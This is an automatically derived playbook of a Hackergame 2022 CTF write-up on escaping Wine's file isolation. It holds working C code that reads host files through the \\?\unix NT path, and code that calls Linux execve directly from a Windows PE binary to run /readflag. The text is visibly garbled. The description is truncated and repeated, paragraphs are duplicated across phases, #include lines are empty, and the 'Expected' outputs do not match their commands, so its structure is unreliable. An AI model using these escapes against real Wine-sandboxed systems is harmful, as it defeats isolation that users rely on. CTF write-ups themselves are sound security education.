# 杯窗鹅影

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5140E8D51AB6314C`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: official/杯窗鹅影/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/杯窗鹅影/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

题目分类：binary 题目分值：flag1（150）+ flag2（250） 说到上回，小 K 在获得了实验室高性能服务器的访问权限之后就迁移了数据（他直到现在都还不知道自己的家目录备份被 Eve 下载了）。之后，为了跑一些别人写的在 Windows 下的计算程序，他安装了 wine 来运行它们。 「你用 wine 跑 Windows 程序，要是中毒了咋办？」 「没关系，大不了把 wineprefix 删了就行。我设置过了磁盘映射，Windows 程序是读不到我的文件的！」 但果真如此吗？ 为了验证这一点，你需要点击「打开/下载题目」按钮，上传你的程序实现以下的目的： 1. /flag1 放置了第一个 flag。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来读取到第一个 flag 吗？ 2. /flag2 放置了第二个 flag，但是需要使用 /readflag 程序才能看到 /flag2 的内容。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来执行 /readflag 程序来读取到第二个 flag 吗？ 提示： 1. 该环境为只读环境，运行在 x86_64 架构的 Linux 上。我们未安装图形库与 32 位的相关运行库，因此需要使用图形界面的 Windows 程序与 32 位的 Windows 程序均无法执行； 2. 包括 start.exe, cmd.exe, winebrowser.exe, wineconsole.exe 在内的部分程序已从环境中删除； 3. 作为参考，你可以在 Lin

## Concept

题目分类：binary 题目分值：flag1（150）+ flag2（250） 说到上回，小 K 在获得了实验室高性能服务器的访问权限之后就迁移了数据（他直到现在都还不知道自己的家目录备份被 Eve 下载了）。之后，为了跑一些别人写的在 Windows 下的计算程序，他安装了 wine 来运行它们。 「你用 wine 跑 Windows 程序，要是中毒了咋办？」 「没关系，大不了把 wineprefix 删了就行。我设置过了磁盘映射，Windows 程序是读不到我的文件的！」 但果真如此吗？ 为了验证这一点，你需要点击「打开/下载题目」按钮，上传你的程序实现以下的目的： 1. /flag1 放置了第一个 flag。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来读取到第一个 flag 吗？ 2. /flag2 放置了第二个 flag，但是需要使用 /readflag 程序才能看到 /flag2 的内容。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来执行 /readflag 程序来读取到第二个 flag 吗？ 提示： 1. 该环境为只读环境，运行在 x86_64 架构的 Linux 上。我们未安装图形库与 32 位的相关运行库，因此需要使用图形界面的 Windows 程序与 32 位的 Windows 程序均无法执行； 2. 包括 start.exe, cmd.exe, winebrowser.exe, wineconsole.exe 在内的部分程序已从环境中删除； 3. 作为参考，你可以在 Lin

## Objective

Reproduce the documented solution for 杯窗鹅影 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 题目描述
- 任意读文件
- 任意读文件 (command 2)
- 任意读文件 (command 3)

## Tools

file

## Phases

### analysis: 题目描述

题目分类：binary 题目分值：flag1（150）+ flag2（250） 说到上回，小 K 在获得了实验室高性能服务器的访问权限之后就迁移了数据（他直到现在都还不知道自己的家目录备份被 Eve 下载了）。之后，为了跑一些别人写的在 Windows 下的计算程序，他安装了 wine 来运行它们。 「你用 wine 跑 Windows 程序，要是中毒了咋办？」 「没关系，大不了把 wineprefix 删了就行。我设置过了磁盘映射，Windows 程序是读不到我的文件的！」 但果真如此吗？ 为了验证这一点，你需要点击「打开/下载题目」按钮，上传你的程序实现以下的目的： 1. /flag1 放置了第一个 flag。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来读取到第一个 flag 吗？ 2. /flag2 放置了第二个 flag，但是需要使用 /readflag 程序才能看到 /flag2 的内容。你能给出一个能在 wine 下运行的 x86_64 架构的 Windows 命令行程序来执行 /readflag 程序来读取到第二个 flag 吗

```c
#include 

int main(void) {
    printf("Hello, world!\n");
    return 0;
}
```

### analysis: 任意读文件

第一小题最简单的 payload 的代码甚至只要学过 C 的文件 API 的人都能写出来： 没错，就这么简单就能访问到 Linux 下的文件。这并不需要上面提到的 Z: -> / 的磁盘映射。但是写题解的时候本地测试发现这个 payload 好像不行，最后发现这个行为和当前工作目录（cwd）有关。在容器里跑的时候，cwd 是 /，所以能访问到 /flag1。 那么有没有其他的方法，即使在 cwd 改变的情况下也可以读取到 /flag1 呢？如果去翻一下 wine 生成的配置目录，可以看到一些有意思的东西： 所以上面的程序修改为： 就可以了。这个路径语法是 Windows NT 系列系统的内部路径表示格式，例如在 Windows 下我们常用的这个路径格式： 它的等价路径是： 很显然，wine 自己做了一些特别的处理来方便程序访问 Linux 的文件（否则会出现类似于删掉磁盘映射之后 wine 运行的 Windows 程序无法访问到 Linux 的字体的情况）。只是这样的隐藏接口，也可以被我们利用，实现出乎意料的事情。

```c
#include 
#include 

int main() {
    FILE *f = fopen("/flag1", "r");
    if (!f) {
        puts("Failed!");
        exit(1);
    } else {
        puts("Succeed!");
    }
    char buf[5000] = {};
    fgets(buf, 5000, f);
    printf("%s\n", buf);
    return 0;
}
```

**Expected:** C:\Windows\explorer.exe
...
\\?\C:\Windows\explorer.exe

### analysis: 任意读文件 (command 2)

第一小题最简单的 payload 的代码甚至只要学过 C 的文件 API 的人都能写出来： 没错，就这么简单就能访问到 Linux 下的文件。这并不需要上面提到的 Z: -> / 的磁盘映射。但是写题解的时候本地测试发现这个 payload 好像不行，最后发现这个行为和当前工作目录（cwd）有关。在容器里跑的时候，cwd 是 /，所以能访问到 /flag1。 那么有没有其他的方法，即使在 cwd 改变的情况下也可以读取到 /flag1 呢？如果去翻一下 wine 生成的配置目录，可以看到一些有意思的东西： 所以上面的程序修改为： 就可以了。这个路径语法是 Windows NT 系列系统的内部路径表示格式，例如在 Windows 下我们常用的这个路径格式： 它的等价路径是： 很显然，wine 自己做了一些特别的处理来方便程序访问 Linux 的文件（否则会出现类似于删掉磁盘映射之后 wine 运行的 Windows 程序无法访问到 Linux 的字体的情况）。只是这样的隐藏接口，也可以被我们利用，实现出乎意料的事情。

```bash
pwd
/home/user/.wine
grep unix user.reg | head -n 5
"@Droid Sans Fallback (TrueType)"="\\\\?\\unix\\usr\\share\\fonts\\truetype\\droid\\DroidSansFallbackFull.ttf"
"@Noto Sans CJK HK (TrueType)"="\\\\?\\unix\\usr\\share\\fonts\\opentype\\noto\\NotoSansCJK-Regular.ttc"
"@Noto Sans CJK HK Black (TrueType)"="\\\\?\\unix\\usr\\share\\fonts\\opentype\\noto\\NotoSansCJK-Black.ttc"
"@Noto Sans CJK HK Bold (TrueType)"="\\\\?\\unix\\usr\\share\\fonts\\opentype\\noto\\NotoSansCJK-Bold.ttc"
"@Noto Sans CJK HK DemiLight (TrueType)"="\\\\?\\unix\\usr\\share\\fonts\\opentype\\noto\\NotoSansCJK-DemiLight.ttc"
```

**Expected:** C:\Windows\explorer.exe
...
\\?\C:\Windows\explorer.exe

### analysis: 任意读文件 (command 3)

第一小题最简单的 payload 的代码甚至只要学过 C 的文件 API 的人都能写出来： 没错，就这么简单就能访问到 Linux 下的文件。这并不需要上面提到的 Z: -> / 的磁盘映射。但是写题解的时候本地测试发现这个 payload 好像不行，最后发现这个行为和当前工作目录（cwd）有关。在容器里跑的时候，cwd 是 /，所以能访问到 /flag1。 那么有没有其他的方法，即使在 cwd 改变的情况下也可以读取到 /flag1 呢？如果去翻一下 wine 生成的配置目录，可以看到一些有意思的东西： 所以上面的程序修改为： 就可以了。这个路径语法是 Windows NT 系列系统的内部路径表示格式，例如在 Windows 下我们常用的这个路径格式： 它的等价路径是： 很显然，wine 自己做了一些特别的处理来方便程序访问 Linux 的文件（否则会出现类似于删掉磁盘映射之后 wine 运行的 Windows 程序无法访问到 Linux 的字体的情况）。只是这样的隐藏接口，也可以被我们利用，实现出乎意料的事情。

```c
FILE *f = fopen("\\\\?\\unix\\flag1", "r");
```

**Expected:** C:\Windows\explorer.exe
...
\\?\C:\Windows\explorer.exe

### analysis: 任意命令执行

有两种思路：一种是找专门启动程序的有关库函数，然后用 NT Path 作为参数去调用（我了解到的有关题解有使用 _spawnvp() 的）；另一种方法，也是我最开始出题的时候想到的办法，下面会详细介绍。 还记得之前说过，wine 在用户层解决了 Windows 程序使用系统调用的问题吗？那么，如果我在 Windows 程序里面调用 Linux 的系统调用（直接 syscall），会发生什么？ 答案是：能够毫无阻碍地正常调用。（这一点也在 WineHQ Wiki 里面提到了） 因此我们写一个直接调用 execve() 的 PE 程序吧！当然，我们不想和 MinGW 以及 Windows 的 C 库扯上关系，所以这里用内联汇编。 x86_64 架构的 syscall table 可以在网络上搜索。如果在使用 x86_64 下的 Linux，也可以用以下命令得到： 编译得到的这个「Windows 程序」并无法在 Windows 上正确运行，但是这又有什么关系呢？PE 格式说到底只是个容器，里面可以放 Windows 程序，可以放 EFI 程序，当然在这里我们放的是专为 x86_64 Linu

```c
#include 

int main() {
    char *filename = "/readflag";
    printf("filename: %p\n", filename);
    __asm__ ("mov %0, %%rdi \n\t"     // filename
             "mov $0, %%rsi \n\t"     // argv (NULL)
             "mov $0, %%rdx \n\t"     // envp (NULL)
             "mov $59, %%rax \n\t"    // execve(2)
             "syscall"
             :: "m"(filename)
             : "%rax", "%rdi", "%rsi", "%rdx"
             );
    return 0;
}
```

**Expected:** $ ausyscall --dump | grep execve
59      execve
322     execveat

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `official/杯窗鹅影/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/杯窗鹅影/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
